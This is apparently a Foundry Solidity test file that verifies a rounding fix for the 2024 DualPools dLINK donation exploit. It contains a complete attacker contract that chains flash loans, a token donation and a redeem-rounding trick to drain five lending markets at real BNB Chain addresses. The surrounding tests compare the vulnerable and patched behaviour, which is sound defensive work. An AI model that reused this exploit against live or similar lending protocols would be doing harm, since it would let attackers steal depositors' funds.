// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the DualPools (Feb 2024) dLINK donation / redeem-rounding exploit.
//
// The fix (patch/fix.diff): VToken.redeemFresh() rounds
// `redeemTokens = redeemAmountIn / exchangeRate` UP whenever the division truncates, so a
// redeemUnderlying() can never pay out more underlying than the burned dLINK are worth.
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/VToken.sol) compiled with the on-chain implementation's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode. It is etched over the dLINK
// implementation 0xfFFed596… (the dLINK proxy 0x8fBCC8… delegates to it).
//
// Run offline: _shared/run_poc.sh 2024-02-DualPools_exp --match-path test/DualPools_patch.sol -vv

interface IERC20P {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IWBNBP is IERC20P {
    function deposit() external payable;
    function withdraw(uint256) external;
}

interface IVTokenP {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function mint(uint256) external returns (uint256);
    function mint() external payable;
    function redeem(uint256) external returns (uint256); // Venus markets only (DualPools removed it)
    function redeemUnderlying(uint256) external returns (uint256);
    function borrow(uint256) external returns (uint256);
    function repayBorrow(uint256) external returns (uint256);
    function exchangeRateCurrent() external returns (uint256);
}

interface IComptrollerP {
    function enterMarkets(address[] calldata) external returns (uint256[] memory);
}

interface IDPPP {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

interface IPairP {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IV3PoolP {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

IWBNBP constant WBNB = IWBNBP(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20P constant LINK = IERC20P(0xF8A0BF9cF54Bb92F17374d9e9A321E6a111a51bD);
IERC20P constant BUSD = IERC20P(0x55d398326f99059fF775485246999027B3197955);
IERC20P constant BTCB = IERC20P(0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c);
IERC20P constant ETH = IERC20P(0x2170Ed0880ac9A755fd29B2688956BD959F933F8);
IERC20P constant ADA = IERC20P(0x3EE2200Efb3400fAbB9AacF31297cBdD1d435D47);

IVTokenP constant vLINK = IVTokenP(0x650b940a1033B8A1b1873f78730FcFC73ec11f1f);
IVTokenP constant vBUSD = IVTokenP(0xfD5840Cd36d94D7229439859C0112a4185BC0255);
IVTokenP constant vWBNB = IVTokenP(0xA07c5b74C9B40447a954e1466938b865b6BBea36);

IVTokenP constant dLINK = IVTokenP(0x8fBCC81E5983d8347495468122c65E2Dc274eed9);
IVTokenP constant dBTCB = IVTokenP(0xB51F589BD9f69a0089c315521EE2FC848bAB6C0c);
IVTokenP constant dWBNB = IVTokenP(0xB5aAaCcFd69EA45b1A5Aa7E9c7a5e0DB2ce4357e);
IVTokenP constant dETH = IVTokenP(0x5F4a5252880b393a8cc4c01bBA4486Cf7a76075A);
IVTokenP constant dADA = IVTokenP(0xb2cf43E119BFC41554c4445f1867dc9F4cf69deD);
IVTokenP constant dBUSD = IVTokenP(0x514e2A29e98D49C676c93c5805cb83891CE6a9F5);

IComptrollerP constant VENUS = IComptrollerP(0xfD36E2c2a6789Db23113685031d7F16329158384);
IComptrollerP constant DUALPOOLS = IComptrollerP(0x5E5e28029eF37fC97ffb763C4aC1F532bbD4C7A2);

IDPPP constant DPP_1B52 = IDPPP(0x1B525b095b7353c5854Dbf6B0BE5Aa10F3818FaC);
IDPPP constant DPP_8191 = IDPPP(0x81917eb96b397dFb1C6000d28A5bc08c0f05fC1d);
IPairP constant PANCAKE = IPairP(0x824eb9faDFb377394430d2744fa7C42916DE3eCe); // LINK-WBNB
IV3PoolP constant V3POOL = IV3PoolP(0x172fcD41E0913e95784454622d1c3724f546f849);

/// The DeFiHackLabs attack from test/DualPools_exp.sol (same calls, same amounts), moved
/// into its own contract so it can run against both versions.
contract DualPoolsAttacker {
    function attack() external {
        BUSD.approve(address(vBUSD), type(uint256).max);
        LINK.approve(address(vLINK), type(uint256).max);
        LINK.approve(address(dLINK), type(uint256).max);
        DPP_1B52.flashLoan(7_001_000_000_000_000_000, 0, address(this), new bytes(1)); // borrow BUSD
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata data) external {
        if (msg.sender == address(DPP_1B52)) {
            PANCAKE.swap(0, 1000, address(this), data); // pancakeCall
            BUSD.transfer(address(DPP_1B52), 7_001_000_000_000_000_000);
        } else if (msg.sender == address(DPP_8191)) {
            V3POOL.flash(address(this), 70_000_000_000_000_000_000_000, 0, new bytes(1)); // v3 callback
            WBNB.transfer(address(PANCAKE), 59);
        }
    }

    function pancakeCall(address, uint256, uint256, bytes calldata data) external {
        DPP_8191.flashLoan(312_497_349_377_117_598_837, 154_451_704_908_346_387_787_280, address(this), data);
    }

    function pancakeV3FlashCallback(uint256, uint256, bytes calldata) external {
        address[] memory venusMarkets = new address[](2);
        venusMarkets[0] = address(vBUSD);
        venusMarkets[1] = address(vWBNB);
        VENUS.enterMarkets(venusMarkets);
        vBUSD.mint(224_451_704_908_346_387_787_280);
        WBNB.withdraw(312_497_349_377_117_598_837);
        vWBNB.mint{value: 312_497_349_377_117_598_837 wei}();
        vLINK.borrow(11_500_000_000_000_000_000_000);

        dLINK.mint(2);
        LINK.transfer(address(dLINK), 11_499_999_999_999_999_999_998); // donation
        address[] memory dualMarkets = new address[](1);
        dualMarkets[0] = address(dLINK);
        DUALPOOLS.enterMarkets(dualMarkets);
        dWBNB.borrow(50_074_555_376_020_317_788);
        dBTCB.borrow(171_600_491_170_058_684);
        dETH.borrow(3_992_080_357_935_675_366);
        dADA.borrow(6_378_808_489_713_884_698_357);
        dBUSD.borrow(911_577_468_904_829_524_350);
        dLINK.redeemUnderlying(11_499_999_999_999_999_999_898);

        vLINK.repayBorrow(11_500_000_000_000_000_000_000);
        vBUSD.redeem(969_266_514_517_797);
        vWBNB.redeem(1_320_879_335_222);

        BUSD.transfer(address(DPP_8191), 154_451_704_908_346_387_787_280);
        BUSD.transfer(address(V3POOL), 70_007_000_000_000_000_000_000);

        WBNB.deposit{value: 362_571_904_345_528_150_166}();
        WBNB.transfer(address(DPP_8191), 312_497_349_377_117_598_837);
    }

    receive() external payable {}
}

contract DualPoolsPatchTest is Test {
    address constant DLINK_IMPL = 0xFfFed596EdCc9C557f67222C9AfF0FD1a27c5b66;
    uint256 constant SEED_BNB = 0.01 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0xfffed596edcc9c557f67222c9aff0fd1a27c5b66.hex";

    struct Cash {
        uint256 wbnb; // dWBNB is the native-BNB market
        uint256 btcb;
        uint256 eth;
        uint256 ada;
        uint256 busd;
        uint256 link;
    }

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 36_145_772 - 1);
        vm.label(address(dLINK), "dLINK");
        vm.label(DLINK_IMPL, "dLINK impl");
    }

    function _applyPatch() internal {
        vm.etch(DLINK_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _cash() internal view returns (Cash memory c) {
        c.wbnb = address(dWBNB).balance;
        c.btcb = BTCB.balanceOf(address(dBTCB));
        c.eth = ETH.balanceOf(address(dETH));
        c.ada = ADA.balanceOf(address(dADA));
        c.busd = BUSD.balanceOf(address(dBUSD));
        c.link = LINK.balanceOf(address(dLINK));
    }

    function _deployAttacker() internal returns (DualPoolsAttacker a) {
        a = new DualPoolsAttacker{salt: keccak256("DualPools patch test")}();
        vm.label(address(a), "DualPoolsAttacker");
        // The PoC runs the attack from the Foundry test contract, which holds a large BNB
        // balance: vWBNB.redeem() returns ~7.3e12 wei less than was minted, and the final
        // WBNB.deposit() is topped up from that balance. Give the attacker the same headroom.
        vm.deal(address(a), SEED_BNB);
    }

    /// Control: on the original code the attacker walks away with the five borrows and
    /// gets the 11,500 LINK donation back for 1 of its 2 dLINK.
    function test_vulnerable_exploitDrainsMarkets() public {
        Cash memory before = _cash();
        DualPoolsAttacker a = _deployAttacker();
        a.attack();
        Cash memory afterCash = _cash();

        emit log_named_decimal_uint("vulnerable: attacker WBNB", WBNB.balanceOf(address(a)), 18);
        emit log_named_decimal_uint("vulnerable: attacker BTCB", BTCB.balanceOf(address(a)), 18);
        emit log_named_decimal_uint("vulnerable: attacker ETH", ETH.balanceOf(address(a)), 18);
        emit log_named_decimal_uint("vulnerable: attacker ADA", ADA.balanceOf(address(a)), 18);
        emit log_named_decimal_uint("vulnerable: attacker BUSD", BUSD.balanceOf(address(a)), 18);
        emit log_named_uint("vulnerable: attacker dLINK left", dLINK.balanceOf(address(a)));
        emit log_named_decimal_uint("vulnerable: LINK left in dLINK", afterCash.link, 18);

        // DualPools' borrowFresh takes a small loss-based fee, so the market cash drops by
        // slightly less than the requested amounts (< 1e-6 relative).
        assertApproxEqRel(before.wbnb - afterCash.wbnb, 50_074_555_376_020_317_788, 1e12, "dWBNB drained");
        assertApproxEqRel(before.btcb - afterCash.btcb, 171_600_491_170_058_684, 1e12, "dBTCB drained");
        assertApproxEqRel(before.eth - afterCash.eth, 3_992_080_357_935_675_366, 1e12, "dETH drained");
        assertApproxEqRel(before.ada - afterCash.ada, 6_378_808_489_713_884_698_357, 1e12, "dADA drained");
        assertApproxEqRel(before.busd - afterCash.busd, 911_577_468_904_829_524_350, 1e12, "dBUSD drained");
        assertGt(WBNB.balanceOf(address(a)), 50e18, "attacker keeps > 50 WBNB");
        assertGt(BTCB.balanceOf(address(a)), 0.17e18, "attacker keeps the BTCB");
        assertGt(ETH.balanceOf(address(a)), 3.99e18, "attacker keeps the ETH");
        assertGt(ADA.balanceOf(address(a)), 6_378e18, "attacker keeps the ADA");
        assertGt(BUSD.balanceOf(address(a)), 900e18, "attacker keeps ~904 BUSD after flash-loan fees");
        assertEq(dLINK.balanceOf(address(a)), 1, "the 11,500 LINK came back for 1 of 2 dLINK");
        assertLt(afterCash.link, 1e18, "the donation left dLINK");
    }

    /// The patched contract: the same attack reverts as a whole (the 11,500 LINK stay
    /// locked as collateral, so the Venus LINK loan cannot be repaid) and no DualPools
    /// market loses anything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        Cash memory before = _cash();
        DualPoolsAttacker a = _deployAttacker();

        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance")); // vLINK.repayBorrow: no LINK came back
        a.attack();

        Cash memory afterCash = _cash();
        assertEq(afterCash.wbnb, before.wbnb, "dWBNB keeps its BNB");
        assertEq(afterCash.btcb, before.btcb, "dBTCB keeps its BTCB");
        assertEq(afterCash.eth, before.eth, "dETH keeps its ETH");
        assertEq(afterCash.ada, before.ada, "dADA keeps its ADA");
        assertEq(afterCash.busd, before.busd, "dBUSD keeps its BUSD");
        assertEq(afterCash.link, before.link, "dLINK unchanged");
        assertEq(BTCB.balanceOf(address(a)), 0, "attacker got no BTCB");
        assertEq(dLINK.balanceOf(address(a)), 0, "attacker holds no dLINK");
    }

    /// Same patched code, the DualPools part of the attack only (the donation funded with
    /// dealt LINK, no flash loans): the borrows go through against the 11,500 LINK, but the
    /// redeem that used to burn 1 dLINK now costs both and is rejected, so the donation
    /// stays in dLINK backing the debt.
    function test_patched_redeemOfDonationRejected() public {
        _applyPatch();
        address attacker = makeAddr("attacker");
        deal(address(LINK), attacker, 11_500e18);
        Cash memory before = _cash();

        vm.startPrank(attacker);
        LINK.approve(address(dLINK), type(uint256).max);
        assertEq(dLINK.mint(2), 0);
        LINK.transfer(address(dLINK), 11_499_999_999_999_999_999_998);
        address[] memory m = new address[](1);
        m[0] = address(dLINK);
        DUALPOOLS.enterMarkets(m);
        assertEq(dBTCB.borrow(171_600_491_170_058_684), 0, "borrow against the donation still works");
        uint256 err = dLINK.redeemUnderlying(11_499_999_999_999_999_999_898);
        vm.stopPrank();

        emit log_named_uint("patched: redeemUnderlying error code", err);
        assertGt(err, 0, "redeem rejected");
        assertEq(dLINK.balanceOf(attacker), 2, "no dLINK burned");
        assertEq(LINK.balanceOf(attacker), 0, "no LINK returned");
        assertEq(LINK.balanceOf(address(dLINK)), before.link + 11_500e18, "donation stays as collateral");
    }

    /// The patch keeps supply/redeem working for honest users. Another user's 0.333 LINK
    /// transfer makes the exchange rate a non-round 1.000333e18, so redeemUnderlying has to
    /// round: it pays exactly the amount asked and burns ceil(amount / exchangeRate) dLINK
    /// (the original code burned one less). The whole position can still be withdrawn
    /// (DualPools markets have no redeem(tokens), only redeemUnderlying).
    function test_patched_honestMintAndRedeem() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(address(LINK), alice, 1_000e18);
        deal(address(LINK), bob, 1e18);

        vm.prank(alice);
        LINK.approve(address(dLINK), type(uint256).max);
        vm.prank(alice);
        assertEq(dLINK.mint(1_000e18), 0, "mint ok");
        uint256 shares = dLINK.balanceOf(alice);
        vm.prank(bob);
        LINK.transfer(address(dLINK), 0.333e18);
        uint256 rate = dLINK.exchangeRateCurrent();
        emit log_named_uint("patched: alice dLINK", shares);
        emit log_named_uint("patched: exchange rate", rate);

        uint256 amount = 123_456_789_012_345_678_901; // 123.45... LINK
        vm.prank(alice);
        assertEq(dLINK.redeemUnderlying(amount), 0, "redeemUnderlying ok");
        uint256 burned = shares - dLINK.balanceOf(alice);
        emit log_named_uint("patched: dLINK burned for 123.45 LINK", burned);
        emit log_named_uint("patched: original code would burn", amount * 1e18 / rate);
        assertEq(LINK.balanceOf(alice), amount, "paid exactly the amount asked");
        assertEq(burned, amount * 1e18 / rate + 1, "burned = the truncated share count + 1 (rounded up)");
        assertGe(burned * rate / 1e18, amount, "burned dLINK cover the payout");

        uint256 rest = dLINK.balanceOf(alice);
        uint256 restValue = rest * dLINK.exchangeRateCurrent() / 1e18;
        vm.prank(alice);
        assertEq(dLINK.redeemUnderlying(restValue), 0, "withdrawing the rest ok");
        assertEq(dLINK.balanceOf(alice), 0, "position fully closed");
        emit log_named_decimal_uint("patched: alice LINK back in total", LINK.balanceOf(alice), 18);
        assertGt(LINK.balanceOf(alice), 1_000e18, "alice gets her deposit back plus her share of the 0.333 LINK");
    }
}
